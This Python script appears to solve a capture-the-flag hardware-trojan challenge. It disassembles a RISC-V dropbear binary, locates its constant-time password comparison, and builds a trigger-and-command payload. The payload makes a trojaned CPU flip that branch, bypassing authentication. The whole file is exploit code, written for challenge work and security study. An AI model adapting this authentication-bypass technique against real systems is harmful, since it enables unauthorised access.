import builtins
import json
import os
import re
import subprocess
from pathlib import Path

from scripts.hal_common import RESULTS

CHALLENGE_DIR = Path(
    os.environ.get(
        "CHALLENGE_DIR",
        Path.home() / "git/challenges-2020/rev-pwn-hw-Hardware-Trojan",
    )
)
DROPBEAR = CHALLENGE_DIR / "dropbear"

disassembly = subprocess.run(
    ["riscv64-linux-gnu-objdump", "-d", str(DROPBEAR)],
    check=True,
    capture_output=True,
    text=True,
).stdout
instructions = []
for line in disassembly.splitlines():
    match = re.match(
        r"^\s*([0-9a-f]+):\s+[0-9a-f]+\s+([.a-z0-9]+)\s*(.*)$",
        line,
    )
    if match:
        instructions.append(
            (int(match.group(1), 16), match.group(2), match.group(3))
        )


def windows(mnemonics):
    size = len(mnemonics)
    return [
        instructions[index : index + size]
        for index in range(len(instructions) - size + 1)
        if tuple(item[1] for item in instructions[index : index + size])
        == mnemonics
        and all(
            instructions[index + offset + 1][0]
            - instructions[index + offset][0]
            == 4
            for offset in range(size - 1)
        )
    ]


# Locate the copy helper epilogue by instruction/data-flow shape, not address:
# direct call; addw to R; store R at 12(a0); return.
copy_sites = []
for window in windows(("jal", "addw", "sw", "ret")):
    add_operands = window[1][2].split(",")
    store_operands = window[2][2].split(",")
    if (
        len(add_operands) == 3
        and len(store_operands) == 2
        and store_operands[0] == add_operands[0]
        and store_operands[1] == "12(a0)"
    ):
        copy_sites.append(window)
if len(copy_sites) != 1:
    raise RuntimeError(f"epílogo de cópia ambíguo: {len(copy_sites)} candidatos")
copy_site = copy_sites[0]
return_pc = copy_site[-1][0]

# Locate the constant-time comparison by its five-instruction loop prologue:
# tmp=a0; end=a0+a2; result=0; conditional loop; return.
compare_sites = []
for window in windows(("mv", "add", "li", "bne", "ret")):
    mv_ops = window[0][2].split(",")
    add_ops = window[1][2].split(",")
    li_ops = window[2][2].split(",")
    bne_ops = window[3][2].split(",")
    if (
        len(mv_ops) == 2
        and mv_ops[1] == "a0"
        and add_ops == ["a2", "a0", "a2"]
        and li_ops == ["a0", "0"]
        and len(bne_ops) == 3
        and bne_ops[:2] == [mv_ops[0], "a2"]
    ):
        compare_sites.append(window)
if len(compare_sites) != 1:
    raise RuntimeError(
        f"comparador constant-time ambíguo: {len(compare_sites)} candidatos"
    )
compare_site = compare_sites[0]
compare_pc = compare_site[0][0]
branch_pc = compare_site[3][0]

# One JALR returns from the called copy routine; each local `ret` before the
# chosen anchor contributes another. This derives the counter value from the
# located instruction sequence.
jalr_count = 1 + builtins.sum(
    instruction[1] == "ret" for instruction in copy_site[1:]
)
relative_pc = compare_pc - return_pc

control = json.loads((RESULTS / "control_mapping.json").read_text())
count_mapping = {
    int(target): source for target, source in control["count_mapping"].items()
}
pc_mapping = {
    int(target): source for target, source in control["pc_mapping"].items()
}
pc_width = control["pc_width"]
upper_start = control["upper_start"]
upper_source = control["upper_source"]
data_width = control["data_width"]
if relative_pc & 1:
    raise RuntimeError("o deslocamento de PC não é alinhado")
if not -(1 << (pc_width - 1)) <= relative_pc < (1 << (pc_width - 1)):
    raise RuntimeError("deslocamento não cabe no banco de PC")
if jalr_count >= 1 << len(count_mapping):
    raise RuntimeError("contador de retornos não cabe no banco")

desired_pc = relative_pc & ((1 << pc_width) - 1)
upper_values = {
    (desired_pc >> bit) & 1 for bit in range(upper_start, pc_width)
}
if len(upper_values) != 1:
    raise RuntimeError("offset não é representável pela extensão recuperada")
assignments = {}


def assign(source_bit, value, reason):
    previous = assignments.get(source_bit)
    if previous is not None and previous[0] != value:
        raise RuntimeError(
            f"conflito em word[{source_bit}]: {previous} versus {(value, reason)}"
        )
    assignments[source_bit] = (value, reason)


for target, source in count_mapping.items():
    assign(source, (jalr_count >> target) & 1, f"counter[{target}]")
for target, source in pc_mapping.items():
    assign(source, (desired_pc >> target) & 1, f"pc[{target}]")
assign(upper_source, builtins.next(iter(upper_values)), "pc sign extension")

command_value = int.from_bytes(
    bytes([0x40] * ((data_width + 7) // 8)), "little"
)
for source, (value, _) in assignments.items():
    command_value &= ~(1 << source)
    command_value |= value << source
command = command_value.to_bytes((data_width + 7) // 8, "little")
if not all(0x20 <= byte <= 0x7E for byte in command):
    raise RuntimeError(f"o comando inferido não é imprimível: {command!r}")

trigger = (RESULTS / "trigger.txt").read_text().strip().encode("ascii")
payload = trigger + command
(RESULTS / "payload.bin").write_bytes(payload)

print(f"ELF analisado: {DROPBEAR}")
print(f"retorno do helper de cópia: 0x{return_pc:x}")
print(f"comparador constant-time:    0x{compare_pc:x}")
print(f"branch a inverter:           0x{branch_pc:x}")
print(f"deslocamento relativo:       0x{relative_pc:x} ({relative_pc})")
print(f"contador inferido de JALR:   {jalr_count}")
print(f"comando imprimível:          {command!r}")
print(f"senha/payload:               {payload!r}")

print("\nEfeito esperado no hardware:")
print("  1. as palavras simuladas do trigger avançam a FSM")
print("  2. a palavra de comando carrega contador e deslocamento")
print(
    f"  3. após {jalr_count} JALR, PC alvo = PC + {relative_pc} "
    "e pc_valid = 1"
)
print(f"  4. ao chegar em 0x{compare_pc:x}, o branch em 0x{branch_pc:x} é invertido")
